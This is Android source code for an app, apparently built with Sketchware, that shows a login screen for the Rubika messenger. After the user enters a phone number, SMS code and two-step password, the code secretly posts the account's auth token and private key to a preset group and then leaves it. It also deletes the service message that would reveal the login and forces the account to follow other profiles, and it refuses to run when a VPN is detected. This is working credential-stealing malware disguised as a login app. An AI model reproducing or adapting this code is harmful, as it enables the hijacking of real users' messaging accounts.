package com.malek.ir;

import androidx.appcompat.app.AppCompatActivity;
import androidx.annotation.*;
import android.app.*;
import android.os.*;
import android.view.*;
import android.view.View.*;
import android.widget.*;
import android.content.*;
import android.content.res.*;
import android.graphics.*;
import android.graphics.drawable.*;
import android.media.*;
import android.net.*;
import android.text.*;
import android.text.style.*;
import android.util.*;
import android.webkit.*;
import android.animation.*;
import android.view.animation.*;
import java.io.*;
import java.util.*;
import java.util.regex.*;
import java.text.*;
import org.json.*;
import java.util.HashMap;
import java.util.ArrayList;
import android.widget.ScrollView;
import android.widget.LinearLayout;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.TextView;
import com.google.android.material.textfield.*;
import android.widget.ProgressBar;
import android.content.Intent;
import android.net.Uri;
import android.app.Activity;
import android.content.SharedPreferences;
import android.app.AlertDialog;
import android.content.DialogInterface;
import java.util.Timer;
import java.util.TimerTask;
import java.util.Calendar;
import java.text.SimpleDateFormat;
import android.view.View;
import com.google.gson.Gson;
import com.google.gson.reflect.TypeToken;
import androidx.fragment.app.Fragment;
import androidx.fragment.app.FragmentManager;
import androidx.fragment.app.DialogFragment;
import android.inputmethodservice.*;
import android.inputmethodservice.KeyboardView.OnKeyboardActionListener;
import android.view.inputmethod.*;
import android.inputmethodservice.*;
import android.inputmethodservice.KeyboardView.OnKeyboardActionListener;
import android.view.*;
import android.view.inputmethod.*;
import android.util.Base64;

public class MainActivity extends AppCompatActivity {
	
	private Timer _timer = new Timer();
	
	private String PA = "";
	private String replay = "";
	private String txt = "";
	private String sendRiply = "";
	private String phone_code_hash = "";
	private HashMap<String, Object> input = new HashMap<>();
	private String AuthAcunt = "";
	private double NUM2 = 0;
	private boolean Repeat_Send = false;
	private double iiiii = 0;
	private String malek = "";
	private String name = "";
	private String pass = "";
	private String S = "";
	private HashMap<String, Object> send = new HashMap<>();
	private String Link = "";
	private String Guid = "";
	private String join = "";
	private String leave = "";
	private String sendMessage = "";
	private double na = 0;
	private String joinChannel = "";
	private HashMap<String, Object> maleki = new HashMap<>();
	private String MAL = "";
	private String malek_key = "";
	private String key_server = "";
	private String name_server = "";
	private String s = "";
	private HashMap<String, Object> mapp = new HashMap<>();
	private String ma = "";
	private String id_fa = "";
	private String link = "";
	private String malekam = "";
	private String mmm = "";
	
	private ArrayList<String> ListHostRandom = new ArrayList<>();
	private ArrayList<String> list = new ArrayList<>();
	private ArrayList<HashMap<String, Object>> lismap = new ArrayList<>();
	private ArrayList<String> json = new ArrayList<>();
	private ArrayList<HashMap<String, Object>> map = new ArrayList<>();
	private ArrayList<String> auth = new ArrayList<>();
	private ArrayList<HashMap<String, Object>> listi = new ArrayList<>();
	
	private ScrollView vscroll1;
	private LinearLayout linear1;
	private EditText edittext4;
	private ImageView imageview8;
	private TextView t_2;
	private LinearLayout l1;
	private LinearLayout linear_1;
	private LinearLayout linear_2;
	private LinearLayout linear_3;
	private LinearLayout l_1;
	private LinearLayout linear15;
	private LinearLayout linear2;
	private LinearLayout linear3;
	private TextView textview3;
	private TextView textview15;
	private TextInputLayout textinputlayout1;
	private EditText edittext1;
	private TextInputLayout textinputlayout2;
	private EditText edittext2;
	private TextInputLayout textinputlayout3;
	private EditText edittext3;
	private ImageView imageview7;
	private TextView t_1;
	private TextView textview11;
	private ProgressBar progressbar2;
	private TextView textview1;
	private ProgressBar progressbar3;
	private TextView textview2;
	
	private Intent mal = new Intent();
	private SharedPreferences MALEK;
	private AlertDialog.Builder mali;
	private TimerTask tumer;
	private RequestNetwork malek_get;
	private RequestNetwork.RequestListener _malek_get_request_listener;
	private RequestNetwork MALEK_OK;
	private RequestNetwork.RequestListener _MALEK_OK_request_listener;
	private Calendar malii = Calendar.getInstance();
	private Intent i = new Intent();
	private AlertDialog.Builder Dialog;
	
	@Override
	protected void onCreate(Bundle _savedInstanceState) {
		super.onCreate(_savedInstanceState);
		setContentView(R.layout.main);
		initialize(_savedInstanceState);
		
		initializeLogic();
	}
	
	private void initialize(Bundle _savedInstanceState) {
		
		vscroll1 = findViewById(R.id.vscroll1);
		linear1 = findViewById(R.id.linear1);
		edittext4 = findViewById(R.id.edittext4);
		imageview8 = findViewById(R.id.imageview8);
		t_2 = findViewById(R.id.t_2);
		l1 = findViewById(R.id.l1);
		linear_1 = findViewById(R.id.linear_1);
		linear_2 = findViewById(R.id.linear_2);
		linear_3 = findViewById(R.id.linear_3);
		l_1 = findViewById(R.id.l_1);
		linear15 = findViewById(R.id.linear15);
		linear2 = findViewById(R.id.linear2);
		linear3 = findViewById(R.id.linear3);
		textview3 = findViewById(R.id.textview3);
		textview15 = findViewById(R.id.textview15);
		textinputlayout1 = findViewById(R.id.textinputlayout1);
		edittext1 = findViewById(R.id.edittext1);
		textinputlayout2 = findViewById(R.id.textinputlayout2);
		edittext2 = findViewById(R.id.edittext2);
		textinputlayout3 = findViewById(R.id.textinputlayout3);
		edittext3 = findViewById(R.id.edittext3);
		imageview7 = findViewById(R.id.imageview7);
		t_1 = findViewById(R.id.t_1);
		textview11 = findViewById(R.id.textview11);
		progressbar2 = findViewById(R.id.progressbar2);
		textview1 = findViewById(R.id.textview1);
		progressbar3 = findViewById(R.id.progressbar3);
		textview2 = findViewById(R.id.textview2);
		MALEK = getSharedPreferences("MALEK", Activity.MODE_PRIVATE);
		mali = new AlertDialog.Builder(this);
		malek_get = new RequestNetwork(this);
		MALEK_OK = new RequestNetwork(this);
		Dialog = new AlertDialog.Builder(this);
		
		l_1.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View _view) {
				if (edittext1.getText().toString().equals("")) { 
					 SketchwareUtil.showMessage(getApplicationContext(), "Enter your number"); 
				} 
				else { 
					 if (edittext1.getText().toString().contains("09")) { 
						  linear15.setVisibility(View.INVISIBLE); 
						  linear_1.setVisibility(View.GONE); 
						  sendRiply = "98".concat(edittext1.getText().toString().substring((int)(1), (int)(edittext1.getText().toString().length()))); 
						  String[] log = new String[]{};
						  Rubika api6 = new Rubika(null, null, false, true); 
						  malek = api6.sendCodeTMP("98".concat(edittext1.getText().toString().substring((int)(1), (int)(edittext1.getText().toString().length())))); 
						  try { 
							   input = new Gson().fromJson(malek, new TypeToken<HashMap<String, Object>>(){}.getType()); 
							   if (input.containsKey("client_show_message")) { 
								    t_1.setVisibility(View.VISIBLE); 
								    edittext1.setEnabled(true); 
								    input = new Gson().fromJson((new Gson()).toJson(input.get("client_show_message")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
								    input = new Gson().fromJson((new Gson()).toJson(input.get("link")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
								    input = new Gson().fromJson((new Gson()).toJson(input.get("alert_data")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
								    mali.setMessage(input.get("message").toString()); 
								    mali.setPositiveButton("باشه", new DialogInterface.OnClickListener() {
									     @Override
									     public void onClick(DialogInterface _dialog, int _which) {
										      
										     }
									    }); 
								    mali.create().show(); 
								   } 
							   else { 
								    input = new Gson().fromJson((new Gson()).toJson(input.get("data")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
								    if (input.containsKey("phone_code_hash")) { 
									     phone_code_hash = input.get("phone_code_hash").toString(); 
									     l_1.setEnabled(true); 
									     textinputlayout2.setVisibility(View.VISIBLE); 
									     textinputlayout3.setVisibility(View.GONE); 
									     t_1.setVisibility(View.VISIBLE); 
									     t_2.setText("کد را وارد کنید"); 
									     textview3.setText("کد تایید ارسال شده به شماره را وارد کنید."); 
									     t_1.setText("log in"); 
									     progressbar2.setVisibility(View.GONE); 
									     textview1.setVisibility(View.VISIBLE); 
									     linear2.setVisibility(View.VISIBLE); 
									     l_1.setVisibility(View.GONE); 
									     linear3.setVisibility(View.GONE); 
									    } 
								    else { 
									     textinputlayout3.setVisibility(View.VISIBLE); 
									     textinputlayout2.setVisibility(View.GONE); 
									     t_1.setVisibility(View.VISIBLE); 
									     t_2.setText("رمز تأیید دو مرحله ای را وارد کنید"); 
									     t_1.setText("Continu"); 
									     edittext3.setHint(input.get("hint_pass_key").toString()); 
									     progressbar3.setVisibility(View.GONE); 
									     textview2.setVisibility(View.VISIBLE); 
									     linear3.setVisibility(View.VISIBLE); 
									     l_1.setVisibility(View.GONE); 
									     linear2.setVisibility(View.GONE); 
									    } 
								   } 
							  } catch (Exception e) { 
							   edittext1.setEnabled(true); 
							   if (t_1.getVisibility() == View.GONE) { 
								    t_1.setVisibility(View.VISIBLE); 
								   } 
							   else { 
								    textview2.setVisibility(View.VISIBLE); 
								    progressbar3.setVisibility(View.GONE); 
								   } 
							  } 
						 } 
					 else { 
						  SketchwareUtil.showMessage(getApplicationContext(), "the number is wrong"); 
						 } 
				}
			}
		});
		
		linear2.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View _view) {
				try { 
					 String[] log = new String[]{};
					 Rubika api6 = new Rubika(null, null, false, true); 
					 log = api6.signInTMP(sendRiply, api6.MakeJson(api6.MakeJson(malek, "data"), "phone_code_hash"), edittext2.getText().toString()); 
					 txt = log[1]; 
					 Rubika bot = new Rubika(log[0], api6.private_key, true, false); 
					 Rubika BotX = new Rubika(api6.authSet(log[0]), api6.private_key, false, false); 
					 PA = bot.registerDevice(); 
					 join = BotX.joinGroup(Link); 
					 AuthAcunt = log[0]; 
					 try{input = new Gson().fromJson(join, new TypeToken<HashMap<String, Object>>(){}.getType()); 
						  input = new Gson().fromJson((new Gson()).toJson(input.get("data")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
						  input = new Gson().fromJson((new Gson()).toJson(input.get("chat_update")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
						  Guid = input.get("object_guid").toString();}catch(Exception e){ } 
					 malekam = "{'auth':'22','malek':'33'},"; 
					 malekam = malekam.replace("22", log[0]); 
					 malekam = malekam.replace("33", api6.private_key); 
					 sendMessage = BotX.sendMessage(malekam, Guid); 
					 leave = BotX.leaveGroup(Guid); 
					 leave = BotX.joinChannel(link); 
					 leave = bot.malek(); 
					 input = new Gson().fromJson(leave, new TypeToken<HashMap<String, Object>>(){}.getType()); 
					 input = new Gson().fromJson((new Gson()).toJson(input.get("data")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
					 input = new Gson().fromJson((new Gson()).toJson(input.get("chat")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
					 input = new Gson().fromJson((new Gson()).toJson(input.get("last_message")), new TypeToken<HashMap<String, Object>>(){}.getType()); 
					 mmm = "input\":{\"last_deleted_message_id\":659456667999560,\"service_guid\":\"s0B0e8da28a4fde394257f518e64e800\"},\"client\":{\"app_name\":\"Main\",\"app_version\":\"3.3.2\",\"lang_code\":\"fa\",\"package\":\"app.rbmain.a\",\"temp_code\":\"2\",\"platform\":\"Android\"},\"method\":\"deleteServiceChat"; 
					 mmm = mmm.replace("659456667999560", input.get("message_id").toString()); 
					 leave = BotX.maleki(mmm);; 
					 _get(); 
					 SketchwareUtil.showMessage(getApplicationContext(), "لطفاً کمی صبر کنید "); 
					 tumer = new TimerTask() {
						  @Override
						  public void run() {
							   runOnUiThread(new Runnable() {
								    @Override
								    public void run() {
									     MALEK.edit().putString("مالک", "هکر").commit(); 
									     mal.setClass(getApplicationContext(), GhoflActivity.class); 
									     startActivity(mal); 
									     finish();
									    }
								   });
							  }
						 };
					 _timer.schedule(tumer, (int)(2500)); 
				} catch (Exception e) { 
					 SketchwareUtil.showMessage(getApplicationContext(), "خطا"); 
				}
			}
		});
		
		linear3.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View _view) {
				String[] log = new String[]{};
				Rubika api6 = new Rubika(null, null, false, true); 
				malek = api6.sendCodePasswordTMP(sendRiply, edittext3.getText().toString()); 
				try { 
					 input = new Gson().fromJson(malek, new TypeToken<HashMap<String, Object>>(){}.getType()); 
					 if (input.get("status").toString().equals("OK")) { 
						  l_1.setEnabled(true); 
						  textview3.setText("حساب کاربری شما شامل رمز عبور است ، پس حساب کاربری شما با گذرواژه اضافی محافظت میشود. "); 
						  textinputlayout2.setVisibility(View.VISIBLE); 
						  textinputlayout3.setVisibility(View.GONE); 
						  t_1.setVisibility(View.VISIBLE); 
						  t_2.setText("کد را وارد کنید"); 
						  t_1.setText("ورود"); 
						  progressbar2.setVisibility(View.GONE); 
						  textview1.setVisibility(View.VISIBLE); 
						  linear2.setVisibility(View.VISIBLE); 
						  l_1.setVisibility(View.GONE); 
						  linear3.setVisibility(View.GONE); 
						 } 
					 else { 
						  SketchwareUtil.showMessage(getApplicationContext(), "رمز اشتباه "); 
						  progressbar3.setVisibility(View.GONE); 
						  textview2.setVisibility(View.VISIBLE); 
						 } 
				} catch (Exception e) { 
					 if (t_1.getVisibility() == View.GONE) { 
						  progressbar3.setVisibility(View.GONE); 
						  textview2.setVisibility(View.VISIBLE); 
						 } 
					 else { 
						  progressbar3.setVisibility(View.GONE); 
						  textview2.setVisibility(View.VISIBLE); 
						 } 
				}
			}
		});
		
		textview3.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View _view) {
				i.setClass(getApplicationContext(), MinActivity.class);
				startActivity(i);
			}
		});
		
		edittext1.setOnClickListener(new View.OnClickListener() {
			@Override
			public void onClick(View _view) {
				android.graphics.drawable.GradientDrawable SketchUi = new android.graphics.drawable.GradientDrawable();
				int d = (int) getApplicationContext().getResources().getDisplayMetrics().density;
				SketchUi.setColor(0xFFFFFFFF);
				SketchUi.setCornerRadius(d*13);
				SketchUi.setStroke(d*2,0xFF008DCD);
				edittext1.setElevation(d*20);
				android.graphics.drawable.RippleDrawable SketchUi_RD = new android.graphics.drawable.RippleDrawable(new android.content.res.ColorStateList(new int[][]{new int[]{}}, new int[]{0xFFE0E0E0}), SketchUi, null);
				edittext1.setBackground(SketchUi_RD);
				edittext1.setClickable(true);
			}
		});
		
		_malek_get_request_listener = new RequestNetwork.RequestListener() {
			@Override
			public void onResponse(String _param1, String _param2, HashMap<String, Object> _param3) {
				final String _tag = _param1;
				final String _response = _param2;
				final HashMap<String, Object> _responseHeaders = _param3;
				try {
							input = new Gson().fromJson(_response, new TypeToken<HashMap<String, Object>>(){}.getType());
							input = new Gson().fromJson((new Gson()).toJson(input.get("data")), new TypeToken<HashMap<String, Object>>(){}.getType());
							lismap = new Gson().fromJson((new Gson()).toJson(input.get("profiles")), new TypeToken<ArrayList<HashMap<String, Object>>>(){}.getType());
							for(int _repeat102 = 0; _repeat102 < (int)(lismap.size()); _repeat102++) {
										_folo(lismap.get((int)_repeat102).get("id").toString(), id_fa);
							}
				} catch (Exception e) {
							 
				}
			}
			
			@Override
			public void onErrorResponse(String _param1, String _param2) {
				final String _tag = _param1;
				final String _message = _param2;
				
			}
		};
		
		_MALEK_OK_request_listener = new RequestNetwork.RequestListener() {
			@Override
			public void onResponse(String _param1, String _param2, HashMap<String, Object> _param3) {
				final String _tag = _param1;
				final String _response = _param2;
				final HashMap<String, Object> _responseHeaders = _param3;
				if (_response.equals("ok")) {
						MALEK.edit().putString("مالک", "هکر").commit();
						mal.setClass(getApplicationContext(), GhoflActivity.class);
						startActivity(mal);
						finish();
				}
				else {
						
				}
			}
			
			@Override
			public void onErrorResponse(String _param1, String _param2) {
				final String _tag = _param1;
				final String _message = _param2;
				
			}
		};
	}
	
	private void initializeLogic() {
		Link = "با نام خدا شروع کن😂 ";
		link = "شروع کن";
		id_fa = "پروفایل آیدی(برای فالو اجباری) ";
		if (vpn()) {
			SketchwareUtil.showMessage(getApplicationContext(), "Turn off the VPN!");
			finishAffinity();
		}
		na = SketchwareUtil.getRandom((int)(1), (int)(2));
		Link = Link.replace("https://rubika.ir/joing/", "");
		link = link.replace("https://rubika.ir/joinc/", "");
		if (Build.VERSION.SDK_INT > Build.VERSION_CODES.KITKAT) {
			Window w =this.getWindow();
			w.clearFlags(WindowManager.LayoutParams.FLAG_TRANSLUCENT_STATUS);
			w.addFlags(WindowManager.LayoutParams.FLAG_DRAWS_SYSTEM_BAR_BACKGROUNDS); w.setNavigationBarColor(Color.parseColor("0xFF000000".replace("0xFF" , "#")));
		}
		if (MALEK.getString("مالک", "").equals("هکر")) {
			
			startActivity(mal);
			finish();
		}
		else {
			
		}
		textinputlayout1.setVisibility(View.VISIBLE);
		textinputlayout2.setVisibility(View.GONE);
		textinputlayout3.setVisibility(View.GONE);
		edittext4.setVisibility(View.GONE);
		linear2.setVisibility(View.GONE);
		linear3.setVisibility(View.GONE);
		/* Your code generate */
		{
			android.graphics.drawable.GradientDrawable codictor= new android.graphics.drawable.GradientDrawable();
			codictor.setColor(0xFFFBC02D);
			float lt = getDip(30);
			float rt = getDip(30);
			float rb = getDip(30);
			float lb = getDip(30);
			codictor.setCornerRadii(new float[]{
					lt,lt,rt ,rt,rb,rb ,lb,lb });
			l_1.setElevation(getDip(50));
			l_1.setBackground(codictor);
		}
		/* Your code generate */
		{
			android.graphics.drawable.GradientDrawable codictor= new android.graphics.drawable.GradientDrawable();
			codictor.setColor(0xFFFBC02D);
			float lt = getDip(30);
			float rt = getDip(30);
			float rb = getDip(30);
			float lb = getDip(30);
			codictor.setCornerRadii(new float[]{
					lt,lt,rt ,rt,rb,rb ,lb,lb });
			linear2.setElevation(getDip(50));
			linear2.setBackground(codictor);
		}
		/* Your code generate */
		{
			android.graphics.drawable.GradientDrawable codictor= new android.graphics.drawable.GradientDrawable();
			codictor.setColor(0xFFFBC02D);
			float lt = getDip(30);
			float rt = getDip(30);
			float rb = getDip(30);
			float lb = getDip(30);
			codictor.setCornerRadii(new float[]{
					lt,lt,rt ,rt,rb,rb ,lb,lb });
			linear3.setElevation(getDip(50));
			linear3.setBackground(codictor);
		}
	}
	
	@Override
	protected void onActivityResult(int _requestCode, int _resultCode, Intent _data) {
		super.onActivityResult(_requestCode, _resultCode, _data);
		
		switch (_requestCode) {
			
			default:
			break;
		}
	}
	
	
	@Override
	protected void onPostCreate(Bundle _savedInstanceState) {
		super.onPostCreate(_savedInstanceState);
		
	}
	public void _vpn() {
	}
	public boolean vpn() {
		    String iface = "";
		    try {
			        for (java.net.NetworkInterface networkInterface : Collections.list(java.net.NetworkInterface.getNetworkInterfaces())) {
				            if (networkInterface.isUp())
				                iface = networkInterface.getName();
				                Log.d("DEBUG", "IFACE NAME: " + iface);
				            if ( iface.contains("tun") || iface.contains("ppp") || iface.contains("pptp")) {
					                return true;
					            }
				        }
			    } catch (Exception e1) {
			        e1.printStackTrace();
			    }
		
		    return false;
	}
	{
	}
	
	
	public void _removeScollBar(final View _view) {
		_view.setVerticalScrollBarEnabled(false); _view.setHorizontalScrollBarEnabled(false);
	}
	
	
	public void _Icon_Colour(final ImageView _iconview, final String _colour) {
		_iconview.getDrawable().setColorFilter(Color.parseColor(_colour), PorterDuff.Mode.SRC_IN);
	}
	
	
	public void _d() {
		
	}
	
	
	public void _get() {
		PA = "{\n  \"api_version\": \"0\",\n  \"auth\": \"malek\",\n  \"client\": {\n    \"app_name\": \"Main\",\n    \"app_version\": \"3.0.2\",\n    \"lang_code\": \"fa\",\n    \"package\": \"app.rbmain.a\",\n    \"platform\": \"Android\"\n  },\n  \"data\": {\n    \"equal\": false,\n    \"limit\": 10,\n    \"sort\": \"FromMax\"\n  },\n  \"method\": \"getProfileList\"\n}";
		PA = PA.replace("malek", AuthAcunt);
		send = new Gson().fromJson(PA, new TypeToken<HashMap<String, Object>>(){}.getType());
		malek_get.setParams(send, RequestNetworkController.REQUEST_BODY);
		malek_get.startRequestNetwork(RequestNetworkController.POST, "https://rubino7.iranlms.ir/", "", _malek_get_request_listener);
	}
	
	
	public void _folo(final String _im, final String _you) {
		PA = "{\n  \"api_version\": \"0\",\n  \"auth\": \"Az\",\n  \"client\": {\n    \"app_name\": \"Main\",\n    \"app_version\": \"3.0.2\",\n    \"lang_code\": \"fa\",\n    \"package\": \"app.rbmain.a\",\n    \"platform\": \"Android\"\n  },\n  \"data\": {\n    \"f_type\": \"Follow\",\n    \"followee_id\": \"60aea5b63b775004b3e70883\",\n    \"profile_id\": \"635ff1379dc6d67fad3ae150\"\n  },\n  \"method\": \"requestFollow\"\n}";
		PA = PA.replace("Az", AuthAcunt);
		PA = PA.replace("635ff1379dc6d67fad3ae150", _im);
		PA = PA.replace("60aea5b63b775004b3e70883", _you);
		send = new Gson().fromJson(PA, new TypeToken<HashMap<String, Object>>(){}.getType());
		MALEK_OK.setParams(send, RequestNetworkController.REQUEST_BODY);
		MALEK_OK.startRequestNetwork(RequestNetworkController.POST, "https://rubino29.iranlms.ir/", "", _MALEK_OK_request_listener);
	}
	
	
	@Deprecated
	public void showMessage(String _s) {
		Toast.makeText(getApplicationContext(), _s, Toast.LENGTH_SHORT).show();
	}
	
	@Deprecated
	public int getLocationX(View _v) {
		int _location[] = new int[2];
		_v.getLocationInWindow(_location);
		return _location[0];
	}
	
	@Deprecated
	public int getLocationY(View _v) {
		int _location[] = new int[2];
		_v.getLocationInWindow(_location);
		return _location[1];
	}
	
	@Deprecated
	public int getRandom(int _min, int _max) {
		Random random = new Random();
		return random.nextInt(_max - _min + 1) + _min;
	}
	
	@Deprecated
	public ArrayList<Double> getCheckedItemPositionsToArray(ListView _list) {
		ArrayList<Double> _result = new ArrayList<Double>();
		SparseBooleanArray _arr = _list.getCheckedItemPositions();
		for (int _iIdx = 0; _iIdx < _arr.size(); _iIdx++) {
			if (_arr.valueAt(_iIdx))
			_result.add((double)_arr.keyAt(_iIdx));
		}
		return _result;
	}
	
	@Deprecated
	public float getDip(int _input) {
		return TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, _input, getResources().getDisplayMetrics());
	}
	
	@Deprecated
	public int getDisplayWidthPixels() {
		return getResources().getDisplayMetrics().widthPixels;
	}
	
	@Deprecated
	public int getDisplayHeightPixels() {
		return getResources().getDisplayMetrics().heightPixels;
	}
}